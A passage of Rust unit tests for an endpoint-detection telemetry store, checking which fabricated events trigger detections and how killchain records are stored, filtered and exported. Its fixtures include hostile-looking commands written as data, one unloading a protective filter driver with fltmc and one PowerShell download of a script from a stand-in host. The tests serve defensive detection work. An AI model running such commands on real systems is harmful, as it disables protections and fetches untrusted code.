                        "owlyHook": { "eventType": 65 },
                        "owlyHv": { "timestamp": 133800000000000000u64, "context": 0xC0000082u64 }
                    }),
                },
                EdrEventRecord {
                    timestamp: 1700000304,
                    time_iso: "2026-11-26T00:06:04Z".to_string(),
                    event_type: "MLE_HYPERVISOR_MSR_TAMPER".to_string(),
                    pid: 7104,
                    process_name: "rk_efer.exe".to_string(),
                    exe_path: r"C:\Temp\rk_efer.exe".to_string(),
                    details: None,
                    raw: serde_json::json!({ "targetMsr": 0xC0000080u64 }),
                },
                EdrEventRecord {
                    timestamp: 1700000305,
                    time_iso: "2026-11-26T00:06:05Z".to_string(),
                    event_type: "MLE_HYPERVISOR_EPT_VIOLATION".to_string(),
                    pid: 7105,
                    process_name: "ept_probe.exe".to_string(),
                    exe_path: r"C:\Temp\ept_probe.exe".to_string(),
                    details: None,
                    raw: serde_json::json!({
                        "owlyHook": { "eventType": 0x10 },
                        "owlyHv": { "timestamp": 133800000000000000u64, "context": 7u64, "memoryAddress": 0x2000u64 }
                    }),
                },
                EdrEventRecord {
                    timestamp: 1700000306,
                    time_iso: "2026-11-26T00:06:06Z".to_string(),
                    event_type: "MLE_SECURITY_DRIVER_TAMPER".to_string(),
                    pid: 7106,
                    process_name: "fltmc.exe".to_string(),
                    exe_path: r"C:\Windows\System32\fltmc.exe".to_string(),
                    details: None,
                    raw: serde_json::json!({ "process": { "cmdLine": "fltmc unload MBRFilter" } }),
                },
                EdrEventRecord {
                    timestamp: 1700000307,
                    time_iso: "2026-11-26T00:06:07Z".to_string(),
                    event_type: "DRIVER_UNLOADED".to_string(),
                    pid: 7107,
                    process_name: "services.exe".to_string(),
                    exe_path: "services.exe".to_string(),
                    details: None,
                    raw: serde_json::json!({ "driver_path": r"C:\Windows\System32\drivers\hyperhv.sys" }),
                },
            ],
        };
        let resp = ingest_edr_events(&store, &events, &batch);
        assert_eq!(resp["ingested"], 7);

        let behaviors = store.get_behaviors(30, None, None);
        assert!(
            behaviors
                .iter()
                .any(|b| b.pid == 7100 && b.detection == "Server.EDR.MbrSector0RawWrite")
        );
        assert!(!behaviors.iter().any(|b| b.pid == 7101));
        assert!(!behaviors.iter().any(|b| b.pid == 7102));
        assert!(
            behaviors
                .iter()
                .any(|b| b.pid == 7104 && b.detection == "Server.Hypervisor.SyscallMsrTamper")
        );
        assert!(
            behaviors
                .iter()
                .any(|b| b.pid == 7105 && b.detection == "Server.Hypervisor.EptViolation")
        );
        assert!(
            behaviors
                .iter()
                .any(|b| b.pid == 7106 && b.detection == "Server.EDR.SecurityDriverTamper")
        );
        assert!(!behaviors.iter().any(|b| b.pid == 7107));
    }

    #[test]
    fn killchain_browse_legacy_fallback_streaming_gzip_and_query_plans() {
        use std::io::{Read, Write};
        let path = tmp_db("kc_stream_and_plans");
        let store = EdrTelemetryStore::open(&path);

        let first = KillchainBatch {
            machine_id: "host-a".into(),
            records: vec![
                KillchainRecord {
                    key: "00000000000000a1".into(),
                    date: "20261126".into(),
                    time: "10:00:00.001".into(),
                    exe: r"C:\Windows\System32\powershell.exe".into(),
                    event: "SCRIPT_BLOCK_ACTIVITY".into(),
                    details: "Invoke-WebRequest".into(),
                    raw: serde_json::json!({"ScriptBlockText": "Invoke-WebRequest https://x.test/p.ps1", "pid": 4104}),
                    count: 2,
                },
                KillchainRecord {
                    key: "00000000000000b2".into(),
                    date: "20261126".into(),
                    time: "10:00:05.002".into(),
                    exe: r"C:\Temp\drop.exe".into(),
                    event: "SANCTUM_GHOST_HUNT".into(),
                    details: "NtAllocateVirtualMemory".into(),
                    raw: serde_json::json!({"syscall_name": "NtAllocateVirtualMemory", "hashes": {"sha256": "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"}}),
                    count: 1,
                },
            ],
            counts: [("00000000000000ff".to_string(), 99)].into(), // non-existent key must NOT raise totals
        };
        assert_eq!(store.ingest_killchain(&first).unwrap(), (2, 0));
        assert_eq!(store.killchain_totals(), (2, 3));

        // Reopen DB so cache must initialize from SQLite, and simulate a legacy row with empty event_type/search.
        drop(store);
        {
            let db = crate::edr_db::EdrDb::open(&path).unwrap();
            let ro = db.open_readonly().unwrap();
            let explain = |sql: &str, args: &[&dyn rusqlite::ToSql]| -> String {
                let q = format!("EXPLAIN QUERY PLAN {sql}");
                let mut st = ro.prepare(&q).unwrap();
                let mut out = String::new();
                let rows = st.query_map(args, |r| r.get::<_, String>(3)).unwrap();
                for row in rows {
                    out.push_str(&row.unwrap());
                    out.push('\n');
                }
                out
            };

            let p_all = explain(
                "SELECT k.key, k.count, (SELECT COUNT(*) FROM killchain_machines m WHERE m.key = k.key), k.data FROM killchain_events k ORDER BY k.first_seen, k.key",
                &[],
            );
            assert!(
                !p_all.contains("USE TEMP B-TREE FOR ORDER BY"),
                "export_killchain should use index without temp sort:\n{p_all}"
            );

            let p_mach = explain(
                "SELECT k.key, m.count, k.count, m.event_date, m.event_time, k.data FROM killchain_machines m JOIN killchain_events k ON k.key = m.key WHERE m.machine = ?1 ORDER BY m.event_date, m.event_time, m.key",
                &[&"host-a"],
            );
            assert!(
                !p_mach.contains("USE TEMP B-TREE FOR ORDER BY"),
                "export_killchain_machine should use index without temp sort:\n{p_mach}"
            );

            let p_browse = explain(
                "SELECT k.key, k.count, (SELECT COUNT(*) FROM killchain_machines m WHERE m.key = k.key), k.first_seen, k.last_seen, k.data FROM killchain_events k ORDER BY k.last_seen DESC, k.key DESC LIMIT ?1",
                &[&50i64],
            );
            assert!(
                !p_browse.contains("USE TEMP B-TREE FOR ORDER BY"),
                "killchain_records newest-first should use index without temp sort:\n{p_browse}"
            );

            let p_sysops = explain(
                "SELECT COUNT(*) FROM edr_events WHERE event_type GLOB 'AGENT_*'",
                &[],
            );
            assert!(
                p_sysops.contains("edr_events_type_id"),
                "AGENT_* stats count should use edr_events_type_id index:\n{p_sysops}"
            );
        }

        // Wipe metadata on one row to verify legacy backward-compat filter fallback.
        {
            let conn = rusqlite::Connection::open(&path).unwrap();
            conn.execute(
                "UPDATE killchain_events SET event_type = '', exe = '', search = '' WHERE key = '00000000000000a1'",
                [],
            )
            .unwrap();
        }

        let store = EdrTelemetryStore::open(&path);
        assert_eq!(store.killchain_totals(), (2, 3));
        assert_eq!(store.killchain_machines().unwrap().len(), 1);

        // Browse + filter on legacy row (SCRIPT_BLOCK_ACTIVITY & invoke-webrequest) and new row (SANCTUM_GHOST_HUNT).
        let ps = store
            .get_killchain_records(
                50,
                None,
                Some("SCRIPT_BLOCK_ACTIVITY"),
                Some("invoke-webrequest"),
            )
            .unwrap();
        assert_eq!(ps.len(), 1);
        assert_eq!(ps[0].key, "00000000000000a1");

        let sanctum = store
            .get_killchain_records(
                50,
                Some("host-a"),
                Some("SCRIPT_BLOCK_ACTIVITY,SANCTUM_GHOST_HUNT"),
                Some("aaaaaaaaaaaaaaaa"),
            )
            .unwrap();
        assert_eq!(sanctum.len(), 1);
        assert_eq!(sanctum[0].key, "00000000000000b2");
        assert_eq!(sanctum[0].count_all, Some(1));

        // Streaming filtered export + gzip roundtrip.
        let mut gz_bytes = Vec::new();
        {
            let mut enc = flate2::write::GzEncoder::new(&mut gz_bytes, flate2::Compression::fast());
            let exported = store
                .stream_export_killchain_to(
                    Some("host-a"),
                    Some("SCRIPT_BLOCK_ACTIVITY"),
                    None,
                    Some(1),
                    &mut enc,
                )
                .unwrap();
            assert_eq!(exported, 1);
            enc.flush().unwrap();
        }
        let mut dec = flate2::read::GzDecoder::new(&gz_bytes[..]);
        let mut gunzipped = String::new();
        dec.read_to_string(&mut gunzipped).unwrap();
        let row: serde_json::Value =
            serde_json::from_str(gunzipped.lines().next().unwrap()).unwrap();
        assert_eq!(row["key"], "00000000000000a1");
        assert_eq!(row["exe"], r"C:\Windows\System32\powershell.exe");
        assert_eq!(row["event"], "SCRIPT_BLOCK_ACTIVITY");
        assert_eq!(row["count"], 2);
        assert_eq!(row["count_all"], 2);
        assert_eq!(row["machine_id"], "host-a");

        // Fast id splice for edr_events streaming export.
        let events = EventLog::new(false);
        ingest_edr_events(
            &store,
            &events,
            &EdrEventBatch {
                machine_id: "host-a".into(),
                events: vec![EdrEventRecord {
                    timestamp: 1700000500,
                    time_iso: "2026-11-26T10:10:00Z".into(),
                    event_type: "SANCTUM_GHOST_HUNT".into(),
                    pid: 999,
                    process_name: "drop.exe".into(),
                    exe_path: r"C:\Temp\drop.exe".into(),
                    details: Some("NtAllocateVirtualMemory".into()),
                    raw: serde_json::json!({"syscall_name": "NtAllocateVirtualMemory"}),
                }],
            },
        );
        let mut raw_stream = Vec::new();
        let n_ev = store
            .stream_export_edr_events_to(
                Some("SANCTUM_GHOST_HUNT,AGENT_START"),
                Some("host-a"),
                Some("ntallocatevirtualmemory"),
                Some(5),
                &mut raw_stream,
            )
            .unwrap();
        assert_eq!(n_ev, 1);
        let ev_line: serde_json::Value = serde_json::from_str(
            std::str::from_utf8(&raw_stream)
                .unwrap()
                .lines()
                .next()
                .unwrap(),
        )
        .unwrap();
        assert!(
            ev_line["id"].as_u64().unwrap() > 0,
            "id splice must rewrite id=0 to rowid"
        );
        assert_eq!(ev_line["event_type"], "SANCTUM_GHOST_HUNT");
    }
}
